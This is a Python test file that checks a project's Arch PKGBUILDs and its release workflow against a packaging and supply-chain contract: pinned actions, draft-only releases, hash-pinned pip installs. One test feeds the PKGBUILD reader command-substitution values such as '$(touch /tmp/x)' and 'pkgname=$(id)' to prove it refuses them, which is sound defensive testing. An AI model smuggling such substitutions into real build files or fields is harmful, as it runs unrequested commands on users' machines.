    for needed in ("python -m installer", "scalable/apps/hearthwire.svg", "plasmoids/$_plugin",
                   "knotifications6/hearthwire.notifyrc", "licenses/$pkgname/LICENSE", "doc/$pkgname/README.md",
                   *(f"hearthwire-settings-{page}" for page in ("general", "ai", "chat"))):
        if needed not in body:
            problems.append(f"hearthwire does not install {needed}")
    return problems


def _widget_steps(widget_text):
    """The widget PKGBUILD's build commands and its package commands (not the per-package licence and README)."""
    parsed = read_pkgbuild(widget_text)
    build = [command for command in _commands(parsed["functions"]["build"]) if command.split()[0] == "python"]
    package = [command for command in _commands(parsed["functions"]["package"]) if "$pkgname" not in command]
    return build, package


def app_problems(text, version, widget_text=None):
    """packaging/arch-hyprland/PKGBUILD: hearthwire-hyprland, as plans 017 section 2, 025 and 027 section 1 say."""
    try:
        parsed = read_pkgbuild(text)
    except ReadError as error:
        return [f"does not parse: {error}"]
    variables = parsed["variables"]
    # Plan 027: the helper and the widget inside, in place of both packages of exactly this version.
    problems = _shared_problems(parsed, version, _relations(APP_RELATIONS, version, variables.get("pkgrel")))
    if variables.get("pkgname") != APP or list(parsed["packages"]) != [APP]:
        return problems + [f"pkgname {variables.get('pkgname')}"]
    if variables.get("arch") != ["x86_64"]:
        problems.append(f"arch {variables.get('arch')}")
    if variables.get("_plugin") != PLUGIN:
        problems.append(f"_plugin {variables.get('_plugin')}")
    depends = variables.get("depends") or []
    if {_bare(entry) for entry in depends} != APP_DEPENDS or len(depends) != len(set(map(_bare, depends))):
        problems.append(f"depends {depends}")
    qtmin, pymin = variables.get("_qtmin", ""), variables.get("_pymin", "")
    if not isinstance(qtmin, str) or not re.fullmatch(r"6\.[1-9][0-9]?", qtmin):
        problems.append(f"_qtmin {qtmin!r} is not 6.N")
    if not isinstance(pymin, str) or not re.fullmatch(r"3\.[1-9][0-9]", pymin):
        problems.append(f"_pymin {pymin!r} is not 3.NN")
    versioned = {f"{name}>={qtmin}" for name in APP_QT} | {f"python>={pymin}", "hicolor-icon-theme"}
    if set(depends) != versioned:
        problems.append(f"depends {sorted(set(depends) - versioned)} not as {sorted(versioned - set(depends))}")
    # The widget package's own steps, exactly as packaging/arch/PKGBUILD has them: the helper, the
    # plasmoid, the icons and the events.
    build_steps, package_steps = _widget_steps(widget_text if widget_text is not None
                                               else PKGBUILD.read_text(encoding="utf-8"))
    for step in build_steps:
        if step not in _commands(parsed["functions"].get("build", [])):
            problems.append(f"build does not run the widget's `{step}`")
    for step in package_steps:
        if step not in _commands(parsed["functions"].get("package", [])):
            problems.append(f"package does not run the widget's `{step}`")
    if set(variables.get("makedepends") or []) != APP_MAKEDEPENDS:
        problems.append(f"makedepends {variables.get('makedepends')}")
    optional = variables.get("optdepends") or []
    if _names(optional) != APP_OPTIONAL or len(optional) != len(_names(optional)):
        problems.append(f"optdepends {sorted(entry.split(':', 1)[0] for entry in optional)}")
    if APP_LIBSECRET not in optional:
        problems.append("the libsecret optdepend is not the keyring wording")
    # Plasma, KDE Wallet and kdialog only as optdepends (the widget's), never a bar.
    outside = text
    for entry in optional:
        if _bare(entry.split(":", 1)[0]) in APP_PLASMA_OPTIONAL | WIDGET_OPTIONAL:
            outside = outside.replace(f"'{entry}'", "", 1)
    problems += [f"names {found}" for found in sorted({m.group(1) for m in APP_FORBIDDEN.finditer(outside)})]
    problems += cmake_problems(parsed)
    return problems


def _commands(lines):
    """The commands of a function body, continuation lines joined, comments left out."""
    joined, commands = "", []
    for line in lines:
        if line.lstrip().startswith("#"):
            continue
        if line.endswith("\\"):
            joined += line[:-1] + " "
            continue
        commands.append((joined + line).strip())
        joined = ""
    return [command for command in commands if command]


def cmake_problems(parsed):
    problems = []
    build = [shlex.split(command) for command in _commands(parsed["functions"].get("build", []))]
    configure = [words for words in build if words[:1] == ["cmake"] and "--build" not in words]
    if configure != [APP_CMAKE]:
        problems.append(f"configure {configure}, expected {APP_CMAKE}")
    if [words for words in build if words[:2] == ["cmake", "--build"]] != [["cmake", "--build", "build"]]:
        problems.append("build is not exactly `cmake --build build`")
    install = [shlex.split(command) for command in _commands(parsed["functions"].get("package", []))
               if "cmake" in command]
    if install != [["DESTDIR=$pkgdir", "cmake", "--install", "build"]]:
        problems.append(f"install {install}")
    return problems


def test_the_widget_pkgbuild_is_one_package_with_the_helper_inside():
    assert widget_problems(PKGBUILD.read_text(encoding="utf-8"), _pyproject_version()) == []


def test_the_app_pkgbuild_is_the_contract():
    assert app_problems(APP_PKGBUILD.read_text(encoding="utf-8"), _pyproject_version()) == []


def test_the_widget_and_the_app_never_provide_each_others_name():
    # Task 027 (diagnose-coinstall): when two targets of one pacman transaction conflict and one
    # provides the other's name, libalpm drops the other from the targets with only a warning and
    # installs the rest (pacman 7.1 lib/libalpm/sync.c 536-570): pacman -U of both packages then
    # succeeded with the app alone. Neither may provide the other's name, so pacman refuses them
    # ("unresolvable package conflicts detected"), in one transaction or one after the other. Each
    # conflicts with the other by name, first, so pacman's question and refusal name that package.
    widget = read_pkgbuild(PKGBUILD.read_text(encoding="utf-8"))
    app = read_pkgbuild(APP_PKGBUILD.read_text(encoding="utf-8"))
    for parsed, name, other in ((widget, "hearthwire", APP), (app, APP, "hearthwire")):
        provided = {_bare(entry) for entry in package_field(parsed, name, "provides") or []}
        assert provided == {HELPER}, f"{name} provides {sorted(provided)}"
        assert (package_field(parsed, name, "conflicts") or [None])[0] == other


WIDGET_MUTATIONS = [
    # The 1.2 split back, or another name.
    ("pkgname=hearthwire\n", "pkgname=('hearthwire-helper' 'hearthwire')\n"),
    ("pkgname=hearthwire\n", "pkgbase=hearthwire\npkgname=hearthwire\n"),
    ("pkgname=hearthwire\n", "pkgname=hearthwire-widget\n"),
    # Depends: the helper's and Plasma's, never the separate helper package.
    ("  'python'\n  'hicolor-icon-theme'\n  'plasma-workspace'\n",
     "  \"hearthwire-helper=$pkgver-$pkgrel\"\n  'python'\n  'hicolor-icon-theme'\n  'plasma-workspace'\n"),
    ("  'python'\n  'hicolor-icon-theme'\n  'plasma-workspace'\n", "  'hicolor-icon-theme'\n  'plasma-workspace'\n"),
    ("  'kirigami'\n  'kcmutils'\n", "  'kcmutils'\n"),
    ("  'kdialog: Stay signed in (passphrase prompts)'\n", ""),
    ("  'libsecret: ", "  'zenity: x'\n  'libsecret: "),
    ("  'python-wheel'\n", "  'python-wheel'\n  'kirigami'\n"),
    ("arch=('any')", "arch=('x86_64')"),
    ('source=("$pkgname-$pkgver.tar.gz")', 'source=("https://example.org/$pkgname-$pkgver.tar.gz")'),
    ("pkgver=", "echo hi\npkgver="),
    # Plan 027 section 1: exactly these relations.
    ('provides=("hearthwire-helper=$pkgver-$pkgrel")\n', ""),
    ('provides=("hearthwire-helper=$pkgver-$pkgrel")', "provides=('hearthwire-helper')"),
    ('provides=("hearthwire-helper=$pkgver-$pkgrel")', 'provides=("hearthwire-helper=$pkgver")'),
    ("conflicts=('hearthwire-hyprland' 'hearthwire-helper')", "conflicts=('hearthwire-helper')"),
    ("conflicts=('hearthwire-hyprland' 'hearthwire-helper')", "conflicts=('hearthwire-hyprland')"),
    ("conflicts=('hearthwire-hyprland' 'hearthwire-helper')", "conflicts=('hearthwire-helper' 'hearthwire-hyprland')"),
    # Never the app's name (pacman would drop the app from a transaction with both, diagnose-coinstall).
    ('provides=("hearthwire-helper=$pkgver-$pkgrel")', 'provides=("hearthwire-helper=$pkgver-$pkgrel" "hearthwire-hyprland")'),
    ("replaces=('hearthwire-helper')\n", ""),
    ("replaces=('hearthwire-helper')", "replaces=('hearthwire-helper' 'hearthwire-hyprland')"),
    # Every file of the helper and the widget in the one package.
    ('  python -m installer --destdir="$pkgdir" dist/*.whl\n', ""),
    ('  install -Dm0644 assets/hearthwire.svg "$pkgdir/usr/share/icons/hicolor/scalable/apps/hearthwire.svg"\n', ""),
    ('  install -Dm0644 assets/hearthwire.notifyrc "$pkgdir/usr/share/knotifications6/hearthwire.notifyrc"\n', ""),
    ("hearthwire-settings-general hearthwire-settings-ai", "hearthwire-settings-ai"),
    ('  install -Dm0644 README.md "$pkgdir/usr/share/doc/$pkgname/README.md"\n', ""),
]


@pytest.mark.parametrize(("old", "new"), WIDGET_MUTATIONS, ids=[str(n) for n in range(len(WIDGET_MUTATIONS))])
def test_proof_a_widget_pkgbuild_off_the_contract_is_caught(old, new):
    text = PKGBUILD.read_text(encoding="utf-8")
    assert text.count(old) == 1, f"proof fixture out of date: {old!r}"
    assert widget_problems(text.replace(old, new), _pyproject_version())


APP_MUTATIONS = [
    # A Plasma, KDE Wallet or bar package anywhere (security row 2).
    ("  'ollama: ", "  'waybar: a bar'\n  'ollama: "),
    ("  \"qt6-svg>=$_qtmin\"\n", "  \"qt6-svg>=$_qtmin\"\n  'kirigami'\n"),
    ("  \"qt6-svg>=$_qtmin\"\n", "  \"qt6-svg>=$_qtmin\"\n  'libplasma'\n"),
    ("  'openssl: ", "  'kdialog: prompts'\n  'openssl: "),
    ("  'openssl: ", "  'kwallet: unlock'\n  'openssl: "),
    ("  \"qt6-svg>=$_qtmin\"\n", "  \"qt6-svg>=$_qtmin\"\n  'plasma-workspace'\n"),
    ("pkgdesc=\"", "# needs plasma-framework\npkgdesc=\""),
    # Plasma only as optdepends: a Plasma name in a comment or the depends is caught.
    ("  'ollama: ", "  # see plasma-workspace\n  'ollama: "),
    ("  'kirigami: the Plasma widget'\n", ""),
    ("  'kdialog: the Plasma widget: Stay signed in (passphrase prompts)'\n", ""),
    ("  'knotifications: the Plasma widget'\n", "  'knotifications: the Plasma widget'\n  'plasma-desktop: x'\n"),
    # Plan 025: the helper inside, never a dependency on the separate package.
    ("  \"python>=$_pymin\"\n", '  "hearthwire-helper=$pkgver"\n  "python>=$_pymin"\n'),
    ("  \"python>=$_pymin\"\n", "  'hearthwire'\n  \"python>=$_pymin\"\n"),
    ("  \"python>=$_pymin\"\n", ""),
    ("  'hicolor-icon-theme'\n", ""),
    ("  'python-installer'\n", ""),
    ("  'python-build'\n", "  'python-build'\n  'python-pip'\n"),
    # Plan 027 section 1: provides the helper package of this version-release, conflicts with both
    # packages, replaces the helper package. Never provides hearthwire (diagnose-coinstall: pacman
    # would then drop the widget from a transaction with both and install the app alone).
    ('provides=("hearthwire-helper=$pkgver-$pkgrel")\n', ""),
    ('provides=("hearthwire-helper=$pkgver-$pkgrel")',
     'provides=("hearthwire=$pkgver-$pkgrel" "hearthwire-helper=$pkgver-$pkgrel")'),
    ('provides=("hearthwire-helper=$pkgver-$pkgrel")', "provides=('hearthwire' 'hearthwire-helper')"),
    ('provides=("hearthwire-helper=$pkgver-$pkgrel")', "provides=('hearthwire-helper')"),
    ('provides=("hearthwire-helper=$pkgver-$pkgrel")', 'provides=("hearthwire-helper=$pkgver")'),
    ("conflicts=('hearthwire' 'hearthwire-helper')\n", ""),
    ("conflicts=('hearthwire' 'hearthwire-helper')", "conflicts=('hearthwire-helper')"),
    ("conflicts=('hearthwire' 'hearthwire-helper')", "conflicts=('hearthwire')"),
    ("conflicts=('hearthwire' 'hearthwire-helper')", "conflicts=('hearthwire-helper' 'hearthwire')"),
    ("replaces=('hearthwire-helper')\n", ""),
    ("replaces=('hearthwire-helper')", "replaces=('hearthwire' 'hearthwire-helper')"),
    # The widget package's own steps: the helper, the plasmoid, the icons, the events.
    ("  python -m build --wheel --no-isolation\n", ""),
    ('  python -m installer --destdir="$pkgdir" dist/*.whl\n', ""),
    ('  python -m installer --destdir="$pkgdir" dist/*.whl\n', '  python -m installer --destdir="$pkgdir/opt" dist/*.whl\n'),
    ('  install -Dm0644 assets/hearthwire.svg "$pkgdir/usr/share/icons/hicolor/scalable/apps/hearthwire.svg"\n', ""),
    ('  cp -r --no-preserve=mode,ownership plasmoid/. "$pkgdir/usr/share/plasma/plasmoids/$_plugin/"\n', ""),
    ("-type f -exec chmod 0644 {} +", "-type f -exec chmod 0664 {} +"),
    ("  install -Dm0644 assets/hearthwire.notifyrc", "  : assets/hearthwire.notifyrc"),
    ("hearthwire-settings-general hearthwire-settings-ai", "hearthwire-settings-ai"),
    ("_plugin=io.github.flybytechprog.hearthwire\n", "_plugin=io.github.flybytechprog.hearthwire-app\n"),
    # The keyring wording (ledger 65).
    ("unlock the encrypted chat folder with the keyring, and providers", "Secret Service, and providers"),
    ("  'libsecret: unlock the encrypted chat folder with the keyring, and providers that keep their sign-in in "
     "Secret Service (secret-tool)'\n", ""),
    # Exactly the reviewed CMake options (security row 3).
    ("-DHW_FIXTURES=OFF", "-DHW_FIXTURES=ON"),
    ("-DHW_TESTS=OFF", "-DHW_TESTS=ON"),
    ("-DCMAKE_BUILD_TYPE=Release", "-DCMAKE_BUILD_TYPE=Debug"),
    ("-DCMAKE_BUILD_TYPE=Release", "-DCMAKE_BUILD_TYPE=None"),
    ("-DHW_HELPER_PYTHON=/usr/bin/python3", "-DHW_HELPER_PYTHON=/usr/local/bin/python3"),
    ("    -DHW_HELPER_PYTHON=/usr/bin/python3", "    -DHW_HELPER_PYTHON=/usr/bin/python3 \\\n    -DQT_ENABLE_QML_DEBUG=ON"),
    ("    -DHW_FIXTURES=OFF \\\n", ""),
    ("-DCMAKE_INSTALL_PREFIX=/usr", "-DCMAKE_INSTALL_PREFIX=/usr/local"),
    ('DESTDIR="$pkgdir" cmake --install build', 'cmake --install build --prefix "$pkgdir/usr"'),
    ("arch=('x86_64')", "arch=('any')"),
    ("  'ninja'\n", "  'ninja'\n  'git'\n"),
    ("pkgname=hearthwire-hyprland", "pkgname=hearthwire-app"),
    # Task 025 M1: the Qt and Python floors of the prebuilt binary.
    ("  \"qt6-base>=$_qtmin\"\n", "  'qt6-base'\n"),
    ("  \"qt6-webengine>=$_qtmin\"\n", "  'qt6-webengine>=6.8'\n"),
    ("  \"qt6-wayland>=$_qtmin\"\n", "  \"qt6-wayland>=$_qtmin\"\n  'qt6-wayland'\n"),
    ("  \"python>=$_pymin\"\n", "  'python'\n"),
    ("_qtmin=6.", "_qtmin=7."),
    ("_qtmin=6.", "_qtmin=6.x"),
    ("_pymin=3.", "_pymin=2."),
]


@pytest.mark.parametrize(("old", "new"), APP_MUTATIONS, ids=[str(n) for n in range(len(APP_MUTATIONS))])
def test_proof_an_app_pkgbuild_off_the_contract_is_caught(old, new):
    text = APP_PKGBUILD.read_text(encoding="utf-8")
    assert text.count(old) == 1, f"proof fixture out of date: {old!r}"
    assert app_problems(text.replace(old, new), _pyproject_version())


def test_the_app_and_its_cmake_project_have_the_pyproject_version():
    version = _pyproject_version()
    parsed = read_pkgbuild(APP_PKGBUILD.read_text(encoding="utf-8"))
    widget = read_pkgbuild(PKGBUILD.read_text(encoding="utf-8"))
    assert parsed["variables"]["pkgver"] == version
    assert parsed["variables"]["pkgrel"] == widget["variables"]["pkgrel"]
    cmake = (ROOT / "app" / "CMakeLists.txt").read_text(encoding="utf-8")
    assert re.search(rf"(?m)^project\(hearthwire-hyprland VERSION {re.escape(version)} LANGUAGES CXX\)$", cmake)


def _srcinfo(path, folder):
    """``makepkg --printsrcinfo`` of a PKGBUILD as {pkgname or pkgbase: {field: [values]}}, or None without makepkg.

    Run on a copy in ``folder``: makepkg wants a writable build folder (the
    lab gate mounts the repo read-only).
    """
    makepkg = shutil.which("makepkg", path="/usr/bin:/bin")
    if makepkg is None or os.geteuid() == 0:
        return None
    shutil.copyfile(path, folder / "PKGBUILD")
    completed = subprocess.run([makepkg, "--printsrcinfo"], cwd=folder, capture_output=True, text=True,
                               timeout=60, check=False,
                               env={"PATH": "/usr/bin:/bin", "LANG": "C.UTF-8", "HOME": str(folder)})
    assert completed.returncode == 0, completed.stderr
    sections, current = {}, None
    for line in completed.stdout.splitlines():
        if not line.strip():
            continue
        key, _, value = line.strip().partition(" = ")
        if not line.startswith("\t"):
            current = sections.setdefault(value, {})
            continue
        current.setdefault(key, []).append(value)
    return sections


@pytest.mark.parametrize("path", PKGBUILDS, ids=["widget", "app"])
def test_the_reader_agrees_with_makepkg(path, tmp_path):
    # makepkg's own reading (.SRCINFO), where makepkg runs (Arch, not as root).
    sections = _srcinfo(path, tmp_path)
    if sections is None:
        pytest.skip("makepkg not available (or running as root)")
    parsed = read_pkgbuild(path.read_text(encoding="utf-8"))
    base = sections[parsed["variables"].get("pkgbase", parsed["variables"]["pkgname"])]
    for field in ("pkgver", "pkgrel", "makedepends", "source", "sha256sums", "options"):
        value = parsed["variables"].get(field)
        assert base.get(field, []) == ([value] if isinstance(value, str) else value or []), field
    for name in parsed["packages"]:
        for field in ("arch", "depends", "optdepends", "license", "provides", "conflicts", "replaces"):
            stated = sections[name].get(field, base.get(field, []))
            assert stated == (package_field(parsed, name, field) or []), (name, field)


def test_proof_the_reader_refuses_what_it_can_not_read():
    for text in ("pkgname=x\n$(touch /tmp/x)\n", "pkgname=x\nfoo() {\n}\n", "pkgname=x\ndepends=('a'\n",
                 "pkgname=x\nsource=(\"$undefined\")\n", "pkgname=$(id)\n"):
        with pytest.raises(ReadError):
            read_pkgbuild(text)


# --- the workflow -----------------------------------------------------------------------------------


def _jobs(text):
    """{job id: its lines}, read by indentation (no YAML parser in the standard library)."""
    jobs, current, inside = {}, None, False
    for line in text.splitlines():
        if line == "jobs:":
            inside = True
            continue
        if not inside:
            continue
        match = re.fullmatch(r"  ([a-z][a-z0-9-]*):", line)
        if match:
            current = match.group(1)
            jobs[current] = []
        elif current is not None:
            jobs[current].append(line)
    return jobs


def test_the_workflow_triggers_on_tags_and_by_hand_only():
    text = WORKFLOW.read_text(encoding="utf-8")
    head = text.split("\njobs:", 1)[0]
    assert re.search(r'(?m)^on:\n  push:\n    tags:\n      - "v\*"\n  workflow_dispatch:\n', head)
    assert "pull_request" not in head and "branches" not in head
    assert re.search(r"(?m)^permissions: \{\}$", head)


WORKFLOWS = sorted((ROOT / ".github" / "workflows").glob("*.y*ml"))


def pin_problems(text):
    """Actions not pinned to a full commit SHA with a ``# vX.Y.Z`` comment; empty when all are."""
    problems = []
    for line in text.splitlines():
        match = re.fullmatch(r"\s*(?:- )?uses:\s*(\S+)(.*)", line)
        if not match:
            continue
        action, comment = match.groups()
        if action.startswith("./"):
            continue  # A local action in this repository.
        if not re.fullmatch(r"[\w.-]+/[\w./-]+@[0-9a-f]{40}", action):
            problems.append(f"{action}: not pinned to a commit")
        elif not re.fullmatch(r" # v\d+(\.\d+)*", comment):
            problems.append(f"{action}: no version comment")
    return problems


def test_every_action_in_every_workflow_is_pinned_to_a_commit_with_its_version():
    assert {path.name for path in WORKFLOWS} >= {"release.yml", "tests.yml"}
    for path in WORKFLOWS:
        text = path.read_text(encoding="utf-8")
        assert re.search(r"(?m)^\s*(?:- )?uses:", text), path.name
        assert pin_problems(text) == [], path.name


def test_proof_an_unpinned_action_is_caught():
    sha = "3d3c42e5aac5ba805825da76410c181273ba90b1"
    assert pin_problems(f"      - uses: actions/checkout@{sha} # v7.0.1\n        uses: ./local") == []
    assert pin_problems("      - uses: actions/checkout@v7\n") == ["actions/checkout@v7: not pinned to a commit"]
    assert pin_problems(f"        uses: actions/checkout@{sha}\n") == [f"actions/checkout@{sha}: no version comment"]
    assert pin_problems(f"        uses: actions/checkout@{sha[:12]} # v7\n") != []


# The CLI's name and subcommand, split so this file's text never holds the command itself.
RELEASE_CLI = "gh" + " release"
API_CLI = "gh" + " api"


def release_problems(body):
    """The release job must make exactly one draft release, never publish one."""
    joined = re.sub(r"\\\n\s*", " ", body)  # Shell line continuations.
    creates = re.findall(re.escape(RELEASE_CLI) + r" create[^\n]*", joined)
    problems = []
    if len(creates) != 1:
        problems.append(f"{len(creates)} release create commands")
    problems += ["a release that is not a draft" for command in creates
                 if not re.search(r"(?<![\w-])--draft(?![\w=-])", command)]
    if re.search(re.escape(RELEASE_CLI) + r" edit|draft=false", joined):
        problems.append("a step that publishes the release")
    for call in re.findall(re.escape(API_CLI) + r"[^\n]*", joined):
        if "--method GET" not in call or re.search(r"\s(-f|-F|--field|--raw-field|--input|-X)(\s|=)", call):
            problems.append("an API call that can write")
    return problems


def test_proof_a_published_release_is_caught():
    body = f'    run: |\n      {RELEASE_CLI} create "$TAG" --verify-tag --draft \\\n        --title "x" ./a.deb\n'
    assert release_problems(body) == []
    assert release_problems(body.replace(" --draft", "")) == ["a release that is not a draft"]
    assert release_problems(body.replace("--draft", "--draft=false")) == [
        "a release that is not a draft", "a step that publishes the release"]
    assert release_problems(body + f'      {RELEASE_CLI} edit "$TAG" --draft=false\n') == [
        "a step that publishes the release"]
    assert release_problems("    run: echo\n") == ["0 release create commands"]
    assert release_problems(body + f'      {API_CLI} --method GET "repos/x/releases"\n') == []
    assert release_problems(body + f'      {API_CLI} -X POST "repos/x/releases" -f tag_name=v1\n') == [
        "an API call that can write"]
    assert release_problems(body + f'      {API_CLI} "repos/x/releases" -f draft=true\n') == [
        "an API call that can write"]


TAG_PUSH = "github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v')"
WRITING_STEP = re.compile(r"GH_TOKEN|attest-build-provenance|" + re.escape(RELEASE_CLI))


def publish_problems(jobs):
    """Only "publish" writes, only on a tag push, and every step that can write checks that too."""
    problems = []
    for job, body in jobs.items():
        writes = re.findall(r"(?m)^      ([a-z-]+): write$", body) + re.findall(r"write-all", body)
        if job == "publish":
            if sorted(writes) != ["attestations", "contents", "id-token"]:
                problems.append("publish lacks its write permissions")
            if not re.search(rf"(?m)^    if: {re.escape(TAG_PUSH)}$", body):
                problems.append("publish runs without a tag push")
            for step in _steps(body):
                if WRITING_STEP.search(step) and f"        if: {TAG_PUSH}" not in step:
                    problems.append("a publish step that can write has no tag-push condition")
            problems += release_problems(body)
        else:
            if writes:
                problems.append(f"{job}: grants write")
            if not re.search(r"(?m)^    permissions: \{\}$|^    permissions:\n      contents: read$", body):
                problems.append(f"{job}: permissions are not read-only")
            if WRITING_STEP.search(body):
                problems.append(f"{job}: can create or attest a release")
    return problems


def test_only_the_publish_job_may_write_and_only_for_a_tag():
    text = WORKFLOW.read_text(encoding="utf-8")
    jobs = _workflow_jobs()
    assert {"source", "tests", "arch-build", "arch-test", "fedora-build", "fedora-test", "fedora-43-test",
            "ubuntu-build", "ubuntu-test", "hyprland-build", "hyprland-test", "hyprland-widget-test",
            "migration-test", "verify", "publish"} == set(jobs)
    assert publish_problems(jobs) == []
    assert "secrets." not in text
    assert text.count("${{ github.token }}") == jobs["publish"].count("${{ github.token }}") == 2
    assert "${{ github.ref_name }}" not in "\n".join(line for line in text.splitlines() if "run:" in line)


def test_proof_writing_outside_the_tag_push_path_is_caught():
    jobs = _workflow_jobs()
    always = dict(jobs, publish=jobs["publish"].replace(f"    if: {TAG_PUSH}\n", "", 1))
    assert publish_problems(always) == ["publish runs without a tag push"]
    create = jobs["publish"].rsplit(f"        if: {TAG_PUSH}\n", 1)
    unguarded = dict(jobs, publish="".join(create))
    assert publish_problems(unguarded) == ["a publish step that can write has no tag-push condition"]
    writable = dict(jobs, verify=jobs["verify"].replace("      contents: read\n", "      contents: write\n", 1))
    assert publish_problems(writable) == ["verify: grants write", "verify: permissions are not read-only"]
    attesting = dict(jobs, verify=jobs["verify"] + "\n      - name: x\n        uses: actions/attest-build-provenance@x\n")
    assert publish_problems(attesting) == ["verify: can create or attest a release"]


def _image_tag(body):
    """The tag named in a job's ``container: image@sha256:... # name:tag`` comment."""
    match = re.search(r"(?m)^    container: [a-z0-9./-]+@sha256:[0-9a-f]{64} # (\S+)$", body)
    return match.group(1) if match else None


def test_each_distro_builds_lints_and_install_tests_in_its_own_container():
    jobs = _workflow_jobs()
    expected = {"arch": ("archlinux:", "namcap"), "fedora": ("fedora:44", "rpmlint"),
                "ubuntu": ("ubuntu:26.04", "lintian")}
    for distro, (image, lint) in expected.items():
        assert _image_tag(jobs[f"{distro}-build"]).startswith(image)
        assert _image_tag(jobs[f"{distro}-test"]).startswith(image)
        assert lint in jobs[f"{distro}-build"] + jobs[f"{distro}-test"]
        assert "packaging/check-install.sh" in jobs[f"{distro}-test"]
        assert f"needs: [source, {distro}-build]" in jobs[f"{distro}-test"]
    assert ("needs: [source, arch-build, fedora-build, ubuntu-build, hyprland-build, arch-test, fedora-test, "
            "fedora-43-test, ubuntu-test, hyprland-test, hyprland-widget-test, migration-test]") in jobs["verify"]
    # The app: built like the Arch package, install-tested alone and as the Plasma widget; the move
    # from the published 1.2.2 packages (task 027).
    assert _image_tag(jobs["hyprland-build"]) == "archlinux:base-devel"
    assert _image_tag(jobs["hyprland-test"]) == "archlinux:latest"
    assert _image_tag(jobs["hyprland-widget-test"]) == "archlinux:latest"
    assert _image_tag(jobs["migration-test"]) == "archlinux:latest"
    assert "namcap" in jobs["hyprland-build"] and "namcap" in jobs["hyprland-test"]
    assert "packaging/check-install-app.sh" in jobs["hyprland-test"]
    assert "needs: [source, hyprland-build]" in jobs["hyprland-test"]
    assert "needs: [source, arch-build, hyprland-build]" in jobs["hyprland-widget-test"]
    assert "needs: [source, arch-build, hyprland-build]" in jobs["migration-test"]
    assert "needs: [source, arch-build, fedora-build, ubuntu-build, hyprland-build, verify]" in jobs["publish"]
    assert "packaging/source-archive.sh" in jobs["source"]
    assert "sha256sum -- " in jobs["verify"] and "SHA256SUMS" in jobs["publish"]
    assert "RELEASE_NOTES-$VERSION.md" in jobs["publish"]


# --- the audit's supply-chain rules (M1, L1, L2, L3, I1) -------------------------------------------

REQUIREMENTS = ROOT / ".github" / "requirements-test.txt"
CHECK_VERSION = PACKAGING / "check-version.py"
SHA256_CHECK = "sha256sum --check --strict -"


def _workflow_jobs():
    return {job: "\n".join(lines) for job, lines in _jobs(WORKFLOW.read_text(encoding="utf-8")).items()}


def _steps(body):
    """The steps of a job body, one text each (split at ``- name:``)."""
    parts = re.split(r"(?m)^      - (?=name: )", body.split("\n    steps:\n", 1)[1])
    return [part for part in parts if part.strip()]


def _downloads(body):
    return [step for step in _steps(body) if "uses: actions/download-artifact@" in step]


# M1: the tarball job runs no third-party code but checkout and upload-artifact.
ALLOWED_IN_SOURCE = ("actions/checkout@", "actions/upload-artifact@")
FORBIDDEN_IN_SOURCE = re.compile(r"\bpip\b|pytest|venv|setup-python|requirements|npm|make\b|\.\[test\]")


def source_job_problems(body):
    problems = []
    if FORBIDDEN_IN_SOURCE.search(body):
        problems.append("the tarball job installs or runs third-party code")
    for action in re.findall(r"uses: (\S+)", body):
        if not action.startswith(ALLOWED_IN_SOURCE):
            problems.append(f"the tarball job uses {action.split('@')[0]}")
    if re.search(r"(?m)^    needs:", body):
        problems.append("the tarball job waits for another job")
    steps = _steps(body)
    archive = [index for index, step in enumerate(steps) if "packaging/source-archive.sh" in step]
    if len(archive) != 1:
        problems.append("the tarball is not made exactly once")
    return problems


def test_the_tarball_job_runs_no_pip_or_tests():
    jobs = _workflow_jobs()
    assert source_job_problems(jobs["source"]) == []
    assert "fetch-depth: 0" in jobs["source"] and "persist-credentials: false" in jobs["source"]
    assert "sha256: ${{ steps.tarball.outputs.sha256 }}" in jobs["source"]


def test_proof_pip_or_a_test_in_the_tarball_job_is_caught():
    body = _workflow_jobs()["source"]
    for added in ('          python3 -m pip install ".[test]"\n', "          python3 -m pytest\n"):
        mutated = body.replace("      - name: Make the source tarball\n",
                               "      - name: Make the source tarball\n        run: |\n" + added, 1)
        assert "the tarball job installs or runs third-party code" in source_job_problems(mutated)
    with_action = body + "\n      - name: x\n        uses: actions/setup-python@" + "0" * 40 + " # v7.1.0\n"
    assert "the tarball job uses actions/setup-python" in source_job_problems(with_action)
    assert "the tarball job waits for another job" in source_job_problems("    needs: tests\n" + body)


def leaks_from_the_tests_job(jobs):
    problems = []
    tests = jobs["tests"]
    if "upload-artifact" in tests or re.search(r"(?m)^    outputs:", tests):
        problems.append("the tests job can publish something")
    if any("needs.tests.outputs" in body for body in jobs.values()):
        problems.append("a job reads the tests job's outputs")
    if re.search(r"(?m)^    needs:.*\btests\b", jobs["source"]):
        problems.append("the tarball job depends on the tests job")
    return problems


def test_the_tests_job_cannot_feed_the_tarball_or_a_package():
    jobs = _workflow_jobs()
    assert leaks_from_the_tests_job(jobs) == []
    # The builds still wait for the tests to pass.
    for distro in ("arch", "fedora", "ubuntu", "hyprland"):
        assert "    needs: [source, tests]" in jobs[f"{distro}-build"]


def test_proof_a_tests_job_that_uploads_is_caught():
    jobs = _workflow_jobs()
    uploading = dict(jobs, tests=jobs["tests"] + "\n      - name: x\n        uses: actions/upload-artifact@x\n")
    assert leaks_from_the_tests_job(uploading) == ["the tests job can publish something"]
    reading = dict(jobs, publish=jobs["publish"] + "\n      X: ${{ needs.tests.outputs.sha256 }}\n")
    assert leaks_from_the_tests_job(reading) == ["a job reads the tests job's outputs"]


def requirements_problems(text):
    problems = []
    entries = re.split(r"(?m)^(?=[A-Za-z])", "\n".join(line for line in text.splitlines()
                                                     if not line.lstrip().startswith("#")))
    entries = [entry.strip() for entry in entries if entry.strip()]
    if not entries:
        problems.append("no requirements")
    for entry in entries:
        name = entry.split()[0]
        if not re.fullmatch(r"[A-Za-z0-9._-]+==[0-9][0-9A-Za-z.]*", name):
            problems.append(f"{name}: not pinned with ==")
        if not re.search(r"--hash=sha256:[0-9a-f]{64}\b", entry):
            problems.append(f"{name}: no sha256 hash")
    return problems


def pip_problems(text):
    problems = []
    joined = re.sub(r"\\\n\s*", " ", text)  # Shell line continuations.
    for flat in re.findall(r"pip install[^\n]*", joined):
        if "--require-hashes" not in flat or "-r .github/requirements-test.txt" not in flat:
            problems.append(f"unpinned: {flat.strip()}")
        elif re.search(r"\s(\.|\"\.\[test\]\"|'\.\[test\]')(\s|$)", flat):
            problems.append(f"installs the checkout: {flat.strip()}")
    return problems


def test_test_dependencies_are_pinned_with_hashes_in_every_workflow():
    assert requirements_problems(REQUIREMENTS.read_text(encoding="utf-8")) == []
